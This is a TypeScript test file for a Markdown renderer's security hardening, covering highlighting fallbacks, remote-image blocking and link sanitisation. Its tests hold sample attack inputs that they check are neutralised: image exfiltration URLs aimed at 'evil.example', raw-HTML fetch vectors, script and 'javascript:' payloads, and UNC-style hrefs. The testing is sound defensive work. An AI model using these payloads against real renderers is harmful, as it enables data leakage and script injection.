import type { Theme } from '@pierre/highlights/core'
import { afterEach, describe, expect, it, vi } from 'vitest'
import {
  _resetHighlightsWasmForTest,
  _setHighlightsWasmAvailableForTest,
  ensureHighlightsWasm,
} from '~/lib/highlightsEngine'
import { LOCAL_IMAGE_ATTRIBUTE, LOCAL_IMAGE_CLASS, LOCAL_LINK_ATTRIBUTE } from '~/lib/localLinks'
import { createMarkdownProcessor, plainMarkdownProcessor, renderPlainOrSource, renderWithPlainFallback } from '~/lib/markdownProcessor'
import { MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE, MARKDOWN_SOURCE_FALLBACK_NOTICE } from '~/lib/markdownSourceFallback'
import { BLOCKED_IMAGE_CHIP_TEXT } from '~/lib/rehypeBlockRemoteImages'
import { _collectSyntaxStylesForTest } from '~/lib/syntaxStyleClass'
import { loadSyntaxPair, loadSyntaxTheme, syntaxPairFor } from '~/lib/syntaxThemes'
import { syntaxThemePair } from '~/lib/syntaxThemeState'
import { DEFAULT_THEME_ID } from '~/styles/themes'
import { UNTRUSTED_LINK_ATTRIBUTE } from './untrustedLinkAttribute'

type Processor = Parameters<typeof renderWithPlainFallback>[0]

// Every processor exported here must apply the same hardening tail: the
// highlighted one feeds the worker, and the plain one feeds the failure
// fallback and the worker's render when WASM is unavailable. Hardening one but
// not the other would leave the vector open on whichever path rendered the body.
let sharedProcessors: Promise<[string, (md: string) => string][]> | null = null

function processors(): Promise<[string, (md: string) => string][]> {
  sharedProcessors ??= (async () => {
    await ensureHighlightsWasm()
    const themes = await loadSyntaxPair(syntaxThemePair())
    const highlighted = createMarkdownProcessor(themes)
    return [
      [
        'createMarkdownProcessor',
        (md: string) => String(highlighted.processSync(md)),
      ],
      [
        'plainMarkdownProcessor',
        (md: string) => String(plainMarkdownProcessor.processSync(md)),
      ],
    ]
  })()
  return sharedProcessors
}

describe('renderWithPlainFallback', () => {
  it('returns the processor output, parsed, when it succeeds', () => {
    const ok = {
      processSync: (t: string) => `<pre class="highlights">${t}</pre>`,
    } as unknown as Processor
    expect(renderWithPlainFallback(ok, 'const x = 1')).toEqual({ html: '<pre class="highlights">const x = 1</pre>', parsed: true })
  })

  it('degrades to a plain (un-highlighted) render, parsed, when the processor throws', () => {
    const throwing = {
      processSync: () => {
        throw new Error('highlighter boom')
      },
    } as unknown as Processor
    const { html, parsed } = renderWithPlainFallback(throwing, '```js\nconst x = 1\n```')
    expect(html).toContain('const x = 1')
    expect(html).not.toContain('class="highlights')
    // The plain processor parsed the body, so a retry with the highlighter may color it.
    expect(parsed).toBe(true)
  })

  it('warns in development when it falls back', () => {
    // This path takes the WHOLE document down to un-highlighted plain, so it
    // is strictly more severe than the per-block catch beside it -- and that
    // one already dev-warns. Silently swallowing the broader failure left every
    // message in a conversation degraded with no console trace.
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const throwing = {
        processSync: () => {
          throw new Error('highlighter disposed')
        },
      } as unknown as Processor

      renderWithPlainFallback(throwing, 'hello')

      expect(warn).toHaveBeenCalledOnce()
      expect(String(warn.mock.calls[0]?.[0])).toContain('falling back to plain')
    }
    finally {
      warn.mockRestore()
    }
  })

  it('shows the escaped source at once when the parse overflows the stack, with no second parse', () => {
    // The plain processor shares the parser, so a retry would overflow the same way.
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync')
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const overflowing = {
        processSync: () => {
          throw new RangeError('Maximum call stack size exceeded')
        },
      } as unknown as Processor

      const { html, parsed } = renderWithPlainFallback(overflowing, '> > deep <b>raw</b>')

      expect(html).toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(html).toContain(MARKDOWN_SOURCE_FALLBACK_NOTICE)
      expect(html).not.toContain('<b>')
      expect(plain).not.toHaveBeenCalled()
      expect(parsed).toBe(false)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  it('shows the escaped source at once when SpiderMonkey reports the overflow, with no second parse', () => {
    // Firefox throws an InternalError, "too much recursion", where V8 and
    // JavaScriptCore throw a RangeError.
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync')
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const overflowing = {
        processSync: () => {
          const error = new Error('too much recursion')
          error.name = 'InternalError'
          throw error
        },
      } as unknown as Processor

      const { html, parsed } = renderWithPlainFallback(overflowing, '> > deep')

      expect(html).toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(plain).not.toHaveBeenCalled()
      expect(parsed).toBe(false)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  it('shows the escaped source at once for the overflow message of JavaScriptCore', () => {
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync')
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const overflowing = {
        processSync: () => {
          throw new RangeError('Maximum call stack size exceeded.')
        },
      } as unknown as Processor

      const { html, parsed } = renderWithPlainFallback(overflowing, '> > deep')

      expect(html).toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(plain).not.toHaveBeenCalled()
      expect(parsed).toBe(false)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  it('renders plain Markdown for a RangeError that is not a stack overflow', () => {
    // The highlighted pipeline can exceed the longest string on a huge body
    // ("Invalid string length"). The plain processor makes no token spans, so it
    // can still render the body.
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync')
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const failing = {
        processSync: () => {
          throw new RangeError('Invalid string length')
        },
      } as unknown as Processor

      const { html, parsed } = renderWithPlainFallback(failing, '# heading')

      expect(html).toContain('<h1>heading</h1>')
      expect(html).not.toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(plain).toHaveBeenCalledOnce()
      expect(parsed).toBe(true)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  // The overflow test reads the name and the message, so it must not take every
  // RangeError or InternalError, nor a value that only looks like one, for an overflow.
  it.each([
    [
      'an InternalError that is not an overflow',
      () => Object.assign(new Error('allocation size overflow'), { name: 'InternalError' }),
    ],
    [
      'an error of another name with the overflow message',
      () => new TypeError('Maximum call stack size exceeded'),
    ],
    [
      'a thrown value that is not an Error',
      () => ({ name: 'RangeError', message: 'Maximum call stack size exceeded' }),
    ],
    [
      'a thrown string',
      () => 'too much recursion',
    ],
  ])('renders plain Markdown for %s', (_label, thrown) => {
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync')
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const failing = {
        processSync: () => {
          throw thrown()
        },
      } as unknown as Processor

      const { html, parsed } = renderWithPlainFallback(failing, '# heading')

      expect(html).toContain('<h1>heading</h1>')
      expect(html).not.toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(plain).toHaveBeenCalledOnce()
      expect(parsed).toBe(true)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  it('logs the same warning for a parse failure in both processors', () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync').mockImplementation(() => {
      throw new RangeError('Maximum call stack size exceeded')
    })
    try {
      const overflowing = {
        processSync: () => {
          throw new RangeError('Maximum call stack size exceeded')
        },
      } as unknown as Processor

      renderWithPlainFallback(overflowing, 'a')
      renderPlainOrSource('a')

      expect(warn).toHaveBeenCalledTimes(2)
      expect(warn.mock.calls[0]?.[0]).toBe(warn.mock.calls[1]?.[0])
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  it('shows the escaped source when the plain processor throws too', () => {
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync').mockImplementation(() => {
      throw new Error('plugin failure')
    })
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const throwing = {
        processSync: () => {
          throw new Error('highlighter disposed')
        },
      } as unknown as Processor

      const { html, parsed } = renderWithPlainFallback(throwing, '# heading')

      expect(html).toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(html).toContain('# heading')
      expect(html).not.toContain('<h1>')
      expect(plain).toHaveBeenCalledOnce()
      expect(parsed).toBe(false)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })

  it('stays quiet when the processor succeeds', () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const ok = {
        processSync: (t: string) => `<p>${t}</p>`,
      } as unknown as Processor

      renderWithPlainFallback(ok, 'hello')

      expect(warn).not.toHaveBeenCalled()
    }
    finally {
      warn.mockRestore()
    }
  })
})

describe('renderPlainOrSource', () => {
  it('renders plain Markdown without syntax highlighting, parsed', () => {
    const { html, parsed } = renderPlainOrSource('# heading\n\n```js\nconst x = 1\n```')
    expect(html).toContain('<h1>heading</h1>')
    expect(html).toContain('language-js')
    expect(html).not.toContain('class="highlights')
    expect(parsed).toBe(true)
  })

  it('shows the escaped source when the parser throws, and never throws itself', () => {
    const plain = vi.spyOn(plainMarkdownProcessor, 'processSync').mockImplementation(() => {
      throw new RangeError('Maximum call stack size exceeded')
    })
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      let output = { html: '', parsed: true }
      expect(() => {
        output = renderPlainOrSource('<script>alert(1)</script>')
      }).not.toThrow()
      expect(output.html).toContain(MARKDOWN_SOURCE_FALLBACK_ATTRIBUTE)
      expect(output.html).not.toContain('<script>')
      expect(output.parsed).toBe(false)
    }
    finally {
      plain.mockRestore()
      warn.mockRestore()
    }
  })
})

describe('createMarkdownProcessor with @pierre/highlights', () => {
  afterEach(() => {
    _resetHighlightsWasmForTest()
  })

  it('highlights a supported fence, preserves language-* on code, and degrades an unknown fence to plain text', async () => {
    await ensureHighlightsWasm()
    const themes = await loadSyntaxPair(syntaxThemePair())
    const processor = createMarkdownProcessor(themes)

    const md = '```python\nprint(1)\n```\n\n```not-a-language\nstill shown\n```'
    const { html } = renderWithPlainFallback(processor, md)

    expect(html).toContain('class="highlights"')
    expect(html).toContain('class="language-python"')
    expect(html).toContain('class="language-not-a-language"')
    expect(html).toContain('>print<')
    const classes = [
      ...html.matchAll(/class="(hl-[0-9a-z-]+)"/g),
    ].map(m => m[1]!)
    expect(classes.length).toBeGreaterThan(0)
    const styles = _collectSyntaxStylesForTest()
    expect(Object.values(styles).some(decl => decl.includes('--hls-light:'))).toBe(true)
    expect(Object.values(styles).some(decl => decl.includes('--hls-dark:'))).toBe(true)
    // Unknown language renders as one unsplit plain token rather than failing the document.
    expect(html).toMatch(/<span class="hl-[0-9a-z-]+">still shown<\/span>/)
  })

  it('highlights a blockquoted fence', async () => {
    await ensureHighlightsWasm()
    const themes = await loadSyntaxPair(syntaxThemePair())
    const processor = createMarkdownProcessor(themes)

    const md = '> ```python\n> print(1)\n> ```'
    const { html } = renderWithPlainFallback(processor, md)

    expect(html).toContain('class="highlights"')
    expect(html).toContain('class="language-python"')
    expect(html).toContain('>print<')
  })

  it('highlights an ansi fence using the active theme ANSI palette', async () => {
    const ESC = String.fromCharCode(27)
    await ensureHighlightsWasm()
    const themes = await loadSyntaxPair(syntaxThemePair())
    const processor = createMarkdownProcessor(themes)
    const md = `\`\`\`ansi\n${ESC}[32mgreen${ESC}[0m plain\n\`\`\``

    const { html } = renderWithPlainFallback(processor, md)

    expect(html).toContain('class="highlights"')
    expect(html).toContain('class="language-ansi"')
    expect(html).toContain('>green<')
    const greenClass = html.match(/<span class="(hl-[0-9a-z-]+)">green</)?.[1]
    expect(greenClass).toBeDefined()
    const lightHalf = await loadSyntaxTheme(syntaxPairFor(DEFAULT_THEME_ID).light)
    const ansiGreen = lightHalf.style['terminal.ansi.green']!
    expect(_collectSyntaxStylesForTest()[greenClass!]).toContain(ansiGreen)
  })

  it('highlights a mixed-CASE fence by lower-casing the language', async () => {
    await ensureHighlightsWasm()
    const themes = await loadSyntaxPair(syntaxThemePair())
    const processor = createMarkdownProcessor(themes)

    const md = '```Python\nprint(1)\n```'
    const { html } = renderWithPlainFallback(processor, md)

    expect(html).toContain('class="highlights"')
    expect(html).toContain('class="language-python"')
    expect(html).toContain('>print<')
  })

  it('leaves a block unhighlighted when WASM is unavailable without throwing', async () => {
    const themes = await loadSyntaxPair(syntaxThemePair())
    _setHighlightsWasmAvailableForTest(false)
    const processor = createMarkdownProcessor(themes)

    const html = String(processor.processSync('```python\nprint(1)\n```'))

    expect(html).toContain('<pre><code class="language-python">print(1)\n</code></pre>')
    expect(html).not.toContain('class="highlights"')
  })

  it('isolates a per-block tokenization error and dev-warns while highlighting the remaining blocks', async () => {
    await ensureHighlightsWasm()
    const realThemes = await loadSyntaxPair(syntaxThemePair())
    let calls = 0
    const flakyThemes = {
      get light(): Theme {
        calls += 1
        if (calls === 1)
          throw new Error('boom: single block tokenize failure')
        return realThemes.light
      },
      dark: realThemes.dark,
    }
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      const processor = createMarkdownProcessor(flakyThemes)
      const html = String(processor.processSync('```json\n{"a":1}\n```\n\n```python\nprint(1)\n```'))

      // Block 1 degraded to plain without aborting the document.
      expect(html).toContain('<pre><code class="language-json">{"a":1}\n</code></pre>')
      // Block 2 still highlighted cleanly.
      expect(html).toContain('<pre class="highlights"><code class="language-python">')
      expect(html).toContain('>print<')
      expect(warn).toHaveBeenCalledWith(
        expect.stringContaining('failed to highlight a code block'),
        expect.any(Error),
      )
    }
    finally {
      warn.mockRestore()
    }
  })
})

describe('remote-image blocking in both processors', () => {
  it('replaces a remote image with the placeholder (never an <img src="https://...">)', async () => {
    for (const [name, render] of await processors()) {
      const html = render('![diagram](https://evil.example/x.png?leak=secret)')
      expect(html, name).not.toContain('<img')
      expect(html, name).not.toContain('src=')
      expect(html, name).toContain(BLOCKED_IMAGE_CHIP_TEXT)
      // The alt text (the writer's own description) is the fallback and must survive.
      expect(html, name).toContain('>diagram<')
      // ...and the URL is reachable only through a deliberate click, hardened by the
      // sibling link pass rather than a second URL policy.
      expect(html, name).toContain('href="https://evil.example/x.png?leak=secret"')
      expect(html, name).toContain('rel="noopener noreferrer nofollow"')
    }
  })

  it('blocks a protocol-relative src, and does not leave it clickable', async () => {
    for (const [name, render] of await processors()) {
      const html = render('![shot](//evil.example/x.png)')
      expect(html, name).not.toContain('<img')
      expect(html, name).toContain(BLOCKED_IMAGE_CHIP_TEXT)
      expect(html, name).toContain('shot')
      // rehypeMarkdownLinks unwraps the non-http(s) href, so the label is plain text.
      expect(html, name).not.toContain('href="//evil.example/x.png"')
    }
  })

  it('keeps a local image inside an external link hardened as an external anchor wrapping the local image marker', async () => {
    for (const [name, render] of await processors()) {
      const html = render('[![Logo](./logo.svg)](https://example.com)')
      expect(html, name).toContain('href="https://example.com"')
      expect(html, name).toContain(`${UNTRUSTED_LINK_ATTRIBUTE}=""`)
      expect(html, name).toContain(`class="${LOCAL_IMAGE_CLASS}"`)
      expect(html, name).toContain(`${LOCAL_IMAGE_ATTRIBUTE}="./logo.svg"`)
      expect(html, name).not.toContain('<img')
      expect(html, name).not.toContain('src=')
    }
  })

  it('keeps a local image inside a local link wrapped by the local-link marker span', async () => {
    for (const [name, render] of await processors()) {
      const html = render('[![Thumb](./thumb.png)](./doc.md)')
      expect(html, name).toContain(`${LOCAL_LINK_ATTRIBUTE}="./doc.md"`)
      expect(html, name).toContain(`class="${LOCAL_IMAGE_CLASS}"`)
      expect(html, name).toContain(`${LOCAL_IMAGE_ATTRIBUTE}="./thumb.png"`)
      expect(html, name).not.toContain('<a')
      expect(html, name).not.toContain('<img')
    }
  })

  it('passes data: and blob: images through untouched', async () => {
    for (const [name, render] of await processors()) {
      const data = render('![shot](data:image/png;base64,iVBORw0KGgo=)')
      expect(data, name).toContain('<img src="data:image/png;base64,iVBORw0KGgo=" alt="shot">')
      expect(data, name).not.toContain(BLOCKED_IMAGE_CHIP_TEXT)

      const blob = render('![shot](blob:http://localhost:3000/9a1f-uuid)')
      expect(blob, name).toContain('<img src="blob:http://localhost:3000/9a1f-uuid" alt="shot">')
      expect(blob, name).not.toContain(BLOCKED_IMAGE_CHIP_TEXT)
    }
  })

  // The img-only enumeration in rehypeBlockRemoteImages is airtight ONLY because
  // the pipeline never turns raw HTML into elements (remarkRehype runs without
  // allowDangerousHtml and rehype-raw is not in the pipeline): <video>, <source>,
  // <iframe>, srcset and SVG <image> would all fetch without ever hitting the img
  // branch. This pins that load-bearing invariant -- if raw-HTML rendering is ever
  // enabled, this fails and forces the block to grow into a property-keyed
  // allowlist across every URL-bearing element instead of silently reopening the
  // exfiltration vector.
  it('never renders raw HTML into elements (the invariant the img-only block rests on)', async () => {
    const vectors = [
      '<img src="https://evil.example/raw.png">',
      '<video src="https://evil.example/v.mp4" autoplay></video>',
      '<picture><source srcset="https://evil.example/s.png"></picture>',
      '<audio src="https://evil.example/a.mp3"></audio>',
      '<iframe src="https://evil.example/f"></iframe>',
      '<svg><image href="https://evil.example/svg.png"/></svg>',
      '<embed src="https://evil.example/e">',
      '<object data="https://evil.example/o"></object>',
      '<input type="image" src="https://evil.example/i.png">',
    ]
    for (const [name, render] of await processors()) {
      for (const vector of vectors) {
        const html = render(vector)
        expect(html, `${name}: ${vector}`).not.toMatch(/<(?:img|video|source|audio|iframe|svg|image|embed|object|input|picture)\b/i)
        expect(html, `${name}: ${vector}`).toContain('&#x3C;')
      }
    }
  })

  // The other half of the rule above: dropping the run silently was the bug.
  it('keeps a bare angle-bracket run as readable text', async () => {
    for (const [name, render] of await processors()) {
      expect(render('Replace <old-token> with the new one'), name)
        .toContain('Replace &#x3C;old-token> with the new one')
      expect(render('Support a<b and c>d'), name).toContain('Support a&#x3C;b and c>d')
    }
  })

  it('blocks remote images on the renderWithPlainFallback path when highlighting throws', () => {
    // The fallback render must not become a hole in the policy.
    const throwing = {
      processSync: () => {
        throw new Error('highlighter boom')
      },
    } as unknown as Processor
    const { html } = renderWithPlainFallback(throwing, '![diagram](https://evil.example/x.png)')
    expect(html).not.toContain('<img')
    expect(html).toContain(BLOCKED_IMAGE_CHIP_TEXT)
  })
})

describe('link hardening in both processors', () => {
  it('gives an http(s) link target=_blank and the full rel token set', async () => {
    for (const [name, render] of await processors()) {
      const html = render('[docs](https://example.com/a?b=c)')
      expect(html, name).toContain('href="https://example.com/a?b=c"')
      expect(html, name).toContain('target="_blank"')
      expect(html, name).toContain('rel="noopener noreferrer nofollow"')
      expect(html, name).not.toContain('noopener,')
    }
  })

  it('strips native title attributes from http(s) links', async () => {
    for (const [name, render] of await processors()) {
      const html = render('[docs](https://example.com/a "Spoofed title")')
      expect(html, name).toContain('href="https://example.com/a"')
      expect(html, name).toContain('target="_blank"')
      expect(html, name).toContain('rel="noopener noreferrer nofollow"')
      expect(html, name).toContain(`${UNTRUSTED_LINK_ATTRIBUTE}=""`)
      expect(html, name).not.toContain('title=')
    }
  })

  it('strips native title attributes from surviving inline data and blob images', async () => {
    for (const [name, render] of await processors()) {
      const dataHtml = render('[![logo](data:image/png;base64,iVBORw0KGgo= "Spoofed img title")](https://evil.example)')
      expect(dataHtml, name).toContain('<img src="data:image/png;base64,iVBORw0KGgo=" alt="logo">')
      expect(dataHtml, name).not.toContain('title=')

      const blobHtml = render('![shot](blob:http://localhost:3000/9a1f-uuid "Blob title")')
      expect(blobHtml, name).toContain('<img src="blob:http://localhost:3000/9a1f-uuid" alt="shot">')
      expect(blobHtml, name).not.toContain('title=')
    }
  })

  it('marks every surviving link untrusted, so a click reaches the prompt', async () => {
    for (const [name, render] of await processors()) {
      expect(render('[https://good.example](https://evil.example)'), name)
        .toContain(`${UNTRUSTED_LINK_ATTRIBUTE}=""`)
      expect(render('[x](javascript:alert(1))'), name).not.toContain('<a ')
    }
  })

  it('hardens every http(s) link in a document, not just the first', async () => {
    for (const [name, render] of await processors()) {
      const html = render('[one](https://a.example) and [two](http://b.example)')
      expect(html.match(/rel="noopener noreferrer nofollow"/g) ?? [], name).toHaveLength(2)
    }
  })

  it('turns local file and directory links into data-local-link spans while preserving formatted children', async () => {
    const cases: Array<[string, string, string]> = [
      ['[readme](./README.md)', './README.md', '>readme<'],
      ['[`src/app.ts`](src/app.ts)', 'src/app.ts', '<code>src/app.ts</code>'],
      ['[**docs**](../docs/)', '../docs/', '<strong>docs</strong>'],
      ['[abs](/tmp/a.txt)', '/tmp/a.txt', '>abs<'],
      ['[uri](file:///tmp/a.txt)', 'file:///tmp/a.txt', '>uri<'],
    ]
    for (const [name, render] of await processors()) {
      for (const [md, href, expectedChild] of cases) {
        const html = render(md)
        expect(html, `${name}: ${md}`).toContain(`<span ${LOCAL_LINK_ATTRIBUTE}="${href}">`)
        expect(html, `${name}: ${md}`).toContain(expectedChild)
        expect(html, `${name}: ${md}`).not.toContain('<a')
        expect(html, `${name}: ${md}`).not.toContain('href=')
        expect(html, `${name}: ${md}`).not.toContain(UNTRUSTED_LINK_ATTRIBUTE)
      }
    }
  })

  it('unwraps non-http(s), non-local, and dangerous links to plain text', async () => {
    for (const [name, render] of await processors()) {
      for (const href of [
        'mailto:a@b.example',
        'tel:+15551234',
        'javascript:alert(1)',
        '//evil.example/x',
        'file://evil.example/x',
        'file:////evil.example/share/x',
        '\\\\\\\\srv\\\\share\\\\x',
        '/\\evil.example/share/x',
        '%5c%5cevil.example%5cshare%5cx',
        'HttPs://a.example',
        '#section',
        'javascript%3aalert(1)',
        'x://evil.example/a',
        'example.com:8080/x',
      ]) {
        const html = render(`[label](${href})`)
        expect(html, `${name}: ${href}`).not.toContain('<a')
        expect(html, `${name}: ${href}`).not.toContain(LOCAL_LINK_ATTRIBUTE)
        expect(html, `${name}: ${href}`).not.toContain(href)
        expect(html, `${name}: ${href}`).toContain('label')
      }
    }
  })

  it('hardens a link with empty text instead of dropping it', async () => {
    for (const [name, render] of await processors()) {
      const html = render('[](https://example.com/x)')
      expect(html, name).toContain('href="https://example.com/x"')
      expect(html, name).toContain('target="_blank"')
      expect(html, name).toContain('rel="noopener noreferrer nofollow"')
      expect(html, name).toContain('></a>')
    }
  })

  it('leaves a document with no links untouched', async () => {
    for (const [name, render] of await processors()) {
      const html = render('plain text with no link at all')
      expect(html, name).toContain('plain text with no link at all')
      expect(html, name).not.toContain('<a')
    }
  })
})
